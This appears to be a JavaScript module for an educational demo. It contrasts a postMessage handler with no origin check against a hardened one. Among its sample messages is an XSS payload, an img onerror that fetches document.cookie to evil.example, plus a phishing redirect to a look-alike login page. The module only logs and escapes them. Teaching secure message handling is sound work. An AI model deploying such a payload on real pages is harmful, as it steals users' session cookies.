const OK = 'color-mix(in srgb, #2F8A4A 70%, var(--casebook-ink))';
const BAD = 'color-mix(in srgb, #CC4B3C 70%, var(--casebook-ink))';
const BTN = 'padding:6px 12px;border-radius:6px;font:inherit;font-size:13px;cursor:pointer;background:var(--casebook-bg);color:var(--casebook-ink);border:1px solid var(--casebook-border);';
const HELP = 'https://help.northwind-support.com';
const esc = (s) => String(s).replace(/&/g, '&amp;').replace(/</g, '&lt;').replace(/>/g, '&gt;');
const MESSAGES = [
  { from: HELP, who: 'The help widget iframe', trusted: true, data: { type: 'resize', height: 420 } },
  { from: 'https://ads.example.net', who: 'An ad iframe on the same page', trusted: false, data: { type: 'navigate', url: 'https://northwind-login.example.net/' } },
  { from: 'https://evil.example', who: 'A page that opened yours in a popup', trusted: false, data: { type: 'greet', name: '<img src=x onerror="fetch(\'//evil.example/?c=\'+document.cookie)">' } },
  { from: HELP, who: 'The help widget, after a bug on its side', trusted: true, data: { type: 'resize', height: 99999 } },
];

export function initDemo(root) {
  const host = root.querySelector('[data-runner]');
  host.innerHTML = `
    <div style="display:flex;flex-wrap:wrap;gap:8px;margin-top:12px;">
      <button type="button" data-send style="${BTN}font-weight:600;">Deliver all four messages</button>
    </div>
    <div style="display:grid;grid-template-columns:repeat(auto-fit,minmax(230px,1fr));gap:10px;margin-top:10px;">
      ${['broken', 'fixed'].map((k) => `
        <div data-side="${k}" style="padding:10px;border:1px solid var(--casebook-border);border-radius:8px;font-size:12.5px;color:var(--casebook-ink);min-width:0;">
          <div style="font-weight:700;margin-bottom:6px;">${k === 'broken' ? 'No origin check' : 'Origin, source and shape checked'}</div>
          <ol data-log style="margin:0;padding-left:18px;line-height:1.5;"></ol>
          <div data-sum style="margin-top:8px;font-weight:700;"></div>
        </div>`).join('')}
    </div>
    <p data-status role="status" style="margin:8px 0 0;font-size:12.5px;color:var(--casebook-ink-muted);"></p>`;

  const frames = {};
  for (const id of ['help', 'ad', 'popup']) {
    const f = document.createElement('iframe');
    f.hidden = true;
    f.tabIndex = -1;
    f.title = `${id} sender`;
    host.append(f);
    frames[id] = f.contentWindow;
  }
  const helpFrame = frames.help;
  const senderOf = (m) => (m.from === HELP ? frames.help : m.from.includes('ads') ? frames.ad : frames.popup);
  const log = (k, html) => host.querySelector(`[data-side="${k}"] [data-log]`).insertAdjacentHTML('beforeend', `<li style="margin:0 0 6px;overflow-wrap:anywhere;">${html}</li>`);

  function brokenHandler(event) {
    const msg = event.data;
    if (msg.type === 'resize') return `Set the widget height to <code>${esc(msg.height)}px</code>${msg.height > 800 ? ': it now pushes the checkout button off the screen' : ''}`;
    if (msg.type === 'navigate') return `Sent the user to <code>${esc(msg.url)}</code>, a look-alike login page`;
    if (msg.type === 'greet') return `Set <code>innerHTML</code> to the name. The <code>onerror</code> would run and send cookies to evil.example`;
    return 'Ignored';
  }

  function fixedHandler(event) {
    if (event.origin !== HELP || event.source !== helpFrame) return `Ignored: <code>${esc(event.origin)}</code> is not the help widget`;
    const msg = event.data;
    if (msg?.type === 'resize' && Number.isInteger(msg.height) && msg.height >= 100 && msg.height <= 800) return `Set the widget height to <code>${msg.height}px</code>`;
    return `Rejected: <code>${esc(JSON.stringify(msg))}</code> is not a valid message`;
  }

  host.querySelector('[data-send]').addEventListener('click', () => {
    host.querySelectorAll('[data-log]').forEach((l) => { l.innerHTML = ''; });
    const acted = { broken: 0, fixed: 0 };
    const untrustedActed = { broken: 0, fixed: 0 };
    for (const m of MESSAGES) {
      const target = new EventTarget();
      const results = {};
      target.addEventListener('message', (e) => { results.broken = brokenHandler(e); });
      target.addEventListener('message', (e) => { results.fixed = fixedHandler(e); });
      target.dispatchEvent(new MessageEvent('message', { data: m.data, origin: m.from, source: senderOf(m) }));
      for (const k of ['broken', 'fixed']) {
        const did = !/^(Ignored|Rejected)/.test(results[k]);
        const harmful = did && (!m.trusted || (k === 'broken' && m.data.type === 'resize' && m.data.height > 800));
        if (did) acted[k]++;
        if (harmful) untrustedActed[k]++;
        log(k, `<span style="color:var(--casebook-ink-muted);">${m.who}, origin <code>${esc(m.from)}</code></span><br><strong style="color:${harmful ? BAD : did ? OK : 'var(--casebook-ink)'};">${results[k]}</strong>`);
      }
    }
    for (const k of ['broken', 'fixed']) {
      const s = host.querySelector(`[data-side="${k}"] [data-sum]`);
      s.textContent = `Acted on ${acted[k]} of 4. Harmful: ${untrustedActed[k]}.`;
      s.style.color = untrustedActed[k] ? BAD : OK;
    }
    host.querySelector('[data-status]').textContent = 'Each message is a real MessageEvent with the origin a browser would set. The harmful actions are described, not performed.';
  });
}
